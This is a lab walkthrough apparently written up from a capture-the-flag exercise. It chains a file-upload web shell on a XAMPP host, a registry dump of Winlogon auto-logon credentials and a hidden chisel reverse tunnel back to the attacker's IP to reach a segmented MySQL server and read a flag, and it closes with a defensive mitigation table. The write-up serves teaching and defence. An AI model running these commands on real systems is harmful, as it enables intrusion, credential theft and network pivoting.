# Hacksmarter – Staged Lab Walkthrough (0xdf)

## Title & Machine Summary

Target environment: Windows web tier (`web.hacksmarter`, `10.1.219.131`) behind XAMPP/Apache with an unrestricted file-upload vulnerability, and a Linux MariaDB/MySQL tier (`sqlsrv.hacksmarter`, `10.1.73.73:3306`) unreachable from the public network. High-level failure cascade: the initial upload form drops `chisel.exe` on the Windows host; reverse port forwarding through chisel bridges the network gap and exposes MySQL locally; Winlogon auto-logon credentials (`p.richardson` / `^^CThacker66`) from the registry enable database authentication; `admin_api_token` is the lifted flag.

## Reconnaissance

- Services: HTTP (`80`) on `web.hacksmarter`, MySQL (`3306`) on `sqlsrv.hacksmarter`
- `/etc/hosts` entries: `10.1.73.73 sqlsrv.hacksmarter` and `10.1.219.131 web.hacksmarter`
- tun0 IPv4: `10.200.147.174`
- Web shell at `http://web.hacksmarter/hacksmarter/shell.php?cmd=whoami` → `ec2amaz-ibnmck4\j.smith`
- File upload at `http://web.hacksmarter/hacksmarter/upload.php` (field name `fileToUpload`)
- `C:\xampp\passwords.txt` disclosed: MySQL root with no password, default XAMPP defaults
- Chisel server (`chisel server -p 8080 --reverse`) listening on Kali tun0

## Foothold

1. Exploited the file upload vulnerability:
   ```bash
   curl -s -F 'fileToUpload=@/home/kali/Documents/Hacksmarter/New_Hire/chisel.exe' \
     http://web.hacksmarter/hacksmarter/upload.php
   # Output: The file chisel.exe has been successfully uploaded.
   ```
2. Verified the file landed on the Windows host:
   ```text
   dir C:\xampp\htdocs\hacksmarter\uploads
   12/20/2026  11:16 PM        12,036,608 chisel.exe
   ```
3. Confirmed web-shell command execution with `whoami`:
   ```text
   ec2amaz-ibnmck4\j.smith
   ```
4. Retrieved Winlogon registry values via PowerShell through the web shell:
   ```powershell
   powershell -NoP -Command "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' | Select-Object DefaultUserName,DefaultPassword | Format-List"
   # Output:
   # DefaultUserName : p.richardson
   # DefaultPassword : ^^CThacker66
   ```
   The caret `^` is doubled in the stored password; it must be kept as `^^CThacker66` — the one-carets variants (`^CThacker66`, `CThacker66`) were rejected by the MySQL server with `ERROR 1045 (28000): Access denied`.

**Evidence:** `out/step1_recon.txt`, `out/step2_creds.txt`; screenshots: `images/01-recon-web.png`, `images/02-webshell-rce.png`, `images/03-winlogon-creds.png`.

## Lateral Movement & Privilege Boundaries

- The web host (`10.1.219.131`) and the database host (`sqlsrv.hacksmarter`, `10.1.73.73`) are on separate network segments; direct TCP to `10.1.73.73:3306` or `10.1.219.131:3306` from Kali timed out (ICMP ping works, MySQL refused). This segmentation requires an in-process proxy to relay traffic.
- Chisel reverse port forwarding (`chisel server -p 8080 --reverse`) + Windows client (`R:13306:sqlsrv.hacksmarter:3306`) creates a tunnel `127.0.0.1:13306 → sqlsrv.hacksmarter:3306` via the chisel server on port 8080.
- Attempted direct URL fetch of `chisel.exe` from Kali (`http://10.200.147.174:8888/chisel.exe`) failed — `Invoke-WebRequest`, `certutil`, and `curl` all hung or timed out. The upload form was the reliable delivery vector.
- The doubled caret in `^^CThacker66` is a roadblock specific to `cmd.exe` and PowerShell string expansion on Windows; the password stored in the `Winlogon DefaultPassword` value has two caret prefixes that must both be preserved to authenticate to the MariaDB instance.

**Evidence:** `out/step3_tunnel.txt`; screenshot: `images/04-chisel-pivot.png`.

## Privilege Escalation / Database Compromise

1. Started the chisel server on Kali:
   ```bash
   chisel server -p 8080 --reverse
   ```
2. Launched the chisel client in place on Windows from the uploads directory (hidden, no copy to `C:\Windows\Temp`):
   ```powershell
   powershell -NoP -Command "Start-Process 'C:\xampp\htdocs\hacksmarter\uploads\chisel.exe' -ArgumentList 'client','10.200.147.174:8080','R:13306:sqlsrv.hacksmarter:3306' -RedirectStandardOutput 'C:\xampp\htdocs\hacksmarter\uploads\cout.log' -RedirectStandardError 'C:\xampp\htdocs\hacksmarter\uploads\cerr.log' -WindowStyle Hidden"
   ```
3. Verified the reverse tunnel listener on Kali:
   ```text
   LISTEN 0 4096 *:13306 *:* users:(("chisel",pid=10449,fd=7))
   ```
4. Connected to the exposed MySQL instance:
   ```bash
   mysql -h 127.0.0.1 -P 13306 -u p.richardson -p'^^CThacker66' \
     -e 'SELECT * FROM hacksmarter_db.final_config;'
   # Output:
   # id	key_name	key_value
   # 1	admin_api_token	<ADMIN_API_TOKEN_REDACTED>
   # 2	system_status	Operational
   ```

**`key_value` where `key_name = 'admin_api_token'**: `<ADMIN_API_TOKEN_REDACTED>`

All live flag strings in this writeup are replaced with `<ADMIN_API_TOKEN_REDACTED>` in the tables and captions below; the raw output is preserved in `out/step4_flag.txt`.

**Evidence:** `out/step4_flag.txt`; screenshot: `images/05-mariadb-flag.png`.

## Defensive Takeaways

| Weakness | Mitigation |
| --- | --- |
| Unrestricted file upload (`upload.php`) with PHP `system()` calls enabling certutil/curl exec | Whitelist allowed file extensions; store uploads outside the web root; validate MIME type and scan for executable content; disable `system()`, `exec()`, `shell_exec()` in `php.ini` |
| Plaintext Winlogon `DefaultPassword` in registry | Encrypt protected storage (DPAPI); enforce LSA Protection; audit registry for clear-text credentials; avoid auto-logon where possible |
| MySQL listener bound to `0.0.0.0:3306` with passwordless `root` | Bind MySQL to `127.0.0.1` only; use strong passwords; enforce TLS; employ firewall rules (`iptables/nftables`) to restrict port 3306 to application hosts only |
| Chisel reverse tunnel exposed on all interfaces (`*:8080`) without auth | Enable chisel auth (`-a <password>` or `--auth-file`); bind to specific interfaces; use TLS with `--tls-cert`/`-key`; restrict via firewall/SG rules |
| `cmd.exe` caret (`^`) escaping ambiguity in stored passwords | Normalize password storage via reversible encryption or credential management systems; avoid relying on caret-prefix obfuscation; test all password variants during authentication attempts |

## Image References

![Reconnaissance / Web Service](images/01-recon-web.png)

![Webshell RCE / `j.smith`](images/02-webshell-rce.png)

![Winlogon Credentials / `^^CThacker66`](images/03-winlogon-creds.png)

![Chisel Reverse Tunnel `/13306`](images/04-chisel-pivot.png)

![MariaDB `final_config` / Flag Redacted](images/05-mariadb-flag.png)

## Conclusion

The chain from file upload → `chisel.exe` in-place execution → reverse port forwarding → MySQL auth via Winlogon-derived credentials yields the `admin_api_token`. Each stage had distinct roadblocks (network segmentation, certutil/Invoke-WebRequest dead ends, caret-password doubling) that required pivots to the correct tooling and cred paths. Defensively, locking down file upload surfaces, credential storage, and database network exposure closes the entire attack path.
